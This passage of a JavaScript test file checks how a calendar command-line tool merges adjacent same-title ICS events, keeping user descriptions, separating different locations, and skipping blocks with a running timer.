  assert.equal(cal.events.filter((e) => e.summary === 'Task').length, 2, 'the --no-merge block is still separate');
});

test('merge keeps what the user wrote on every block; different locations stay apart (#72 review)', () => {
  const { home, run } = sandbox();
  const ics = path.join(home, 'cal.ics');
  let text = 'BEGIN:VCALENDAR\r\nVERSION:2.0\r\nPRODID:-//Test//EN\r\nEND:VCALENDAR\r\n';
  text = addEvent(text, { uid: 'k1', summary: 'Task', startMs: T(9), endMs: T(10), description: 'first' });
  text = addEvent(text, { uid: 'g1', summary: 'Gym', startMs: T(12), endMs: T(13), location: 'North gym' });
  fs.writeFileSync(ics, text);
  assert.equal(run('init', '--non-interactive', '--vault', path.join(home, 'V'), '--set', `calendar_file=${ics}`, '--set', `timezone=${NY}`, '--set', 'permission_manage_calendar=auto').code, 0);
  // The reviewer's case: the new block's description and location are not lost.
  let r = run('ics', 'add', '--summary', 'Task', '--start', '2026-11-10T10:00', '--end', '2026-11-10T11:00', '--description', 'chapter 3 notes', '--location', 'Library');
  assert.equal(r.code, 0, r.err);
  assert.deepEqual(r.json.merged[0].kept_from_removed, ['description']);
  let cal = parseCalendar(fs.readFileSync(ics, 'utf8'));
  const task = cal.events.filter((e) => e.summary === 'Task');
  assert.equal(task.length, 1);
  assert.equal(task[0].uid, r.json.added, 'added names the merged block (#72 review)');
  assert.ok(run('ics', 'show', r.json.added).code === 0);
  assert.equal(task[0].description, 'first\n\nchapter 3 notes');
  assert.equal(task[0].location, 'Library');
  // Same title, different places: not merged, reported as skipped.
  r = run('ics', 'add', '--summary', 'Gym', '--start', '2026-11-10T13:00', '--end', '2026-11-10T14:00', '--location', 'South gym');
  assert.equal(r.code, 0, r.err);
  assert.equal(r.json.merged, undefined);
  assert.match(r.json.skipped?.[0]?.reason || '', /different locations/, 'add reports what it left apart (#72 review)');
  cal = parseCalendar(fs.readFileSync(ics, 'utf8'));
  assert.equal(cal.events.filter((e) => e.summary === 'Gym').length, 2);
  const m = run('ics', 'merge', '--date', '2026-11-10', '--dry-run');
  assert.match(m.json.skipped[0].reason, /different locations/);
});

test('merge leaves a block with a running timer alone; added/updated always name a real event (#72 review)', () => {
  const { home, run } = sandbox();
  const ics = path.join(home, 'cal.ics');
  // Today, so the time log counts the start as running (an older start is stale).
  const today = todayIn(NY);
  const [y, mo, d] = today.split('-').map(Number);
  const at = (h, m = 0) => zonedToUtc(y, mo, d, h, m, 0, NY);
  let text = 'BEGIN:VCALENDAR\r\nVERSION:2.0\r\nPRODID:-//Test//EN\r\nEND:VCALENDAR\r\n';
  text = addEvent(text, { uid: 'early', summary: 'Task', startMs: at(10), endMs: at(11) });
  text = addEvent(text, { uid: 'late', summary: 'Task', startMs: at(13, 30), endMs: at(15) });
  fs.writeFileSync(ics, text);
  assert.equal(run('init', '--non-interactive', '--vault', path.join(home, 'V'), '--set', `calendar_file=${ics}`, '--set', `timezone=${NY}`, '--set', 'permission_manage_calendar=auto').code, 0);
  // Adding after an existing block: the new block survives and `added` is that block.
  let r = run('ics', 'add', '--summary', 'Task', '--start', `${today}T11:00`, '--end', `${today}T12:00`);
  assert.equal(r.code, 0, r.err);
  const cal = () => parseCalendar(fs.readFileSync(ics, 'utf8'));
  assert.deepEqual(r.json.merged[0].removed, ['early']);
  assert.ok(cal().events.some((e) => e.uid === r.json.added));
  assert.equal(run('ics', 'show', r.json.added).code, 0);
  // Start pressed on the 13:30 block; moving the other block to touch it doesn't merge them.
  const st = run('time', 'start', '--event', 'late');
  assert.equal(st.code, 0, st.err);
  r = run('ics', 'update', r.json.added, '--start', `${today}T12:30`, '--end', `${today}T13:30`);
  assert.equal(r.code, 0, r.err);
  assert.equal(r.json.merged, undefined);
  assert.match(r.json.skipped[0].reason, /timer is running on the 13:30 block/);
  assert.deepEqual(cal().events.map((e) => e.uid).sort(), [r.json.updated, 'late'].sort());
  assert.match(run('ics', 'merge', '--date', today, '--dry-run').json.skipped[0].reason, /timer is running/);
  // Finished: now it merges.
  assert.equal(run('time', 'finish', '--event', 'late').code, 0);
  assert.equal(run('ics', 'merge', '--date', today).json.merges.length, 1);
});
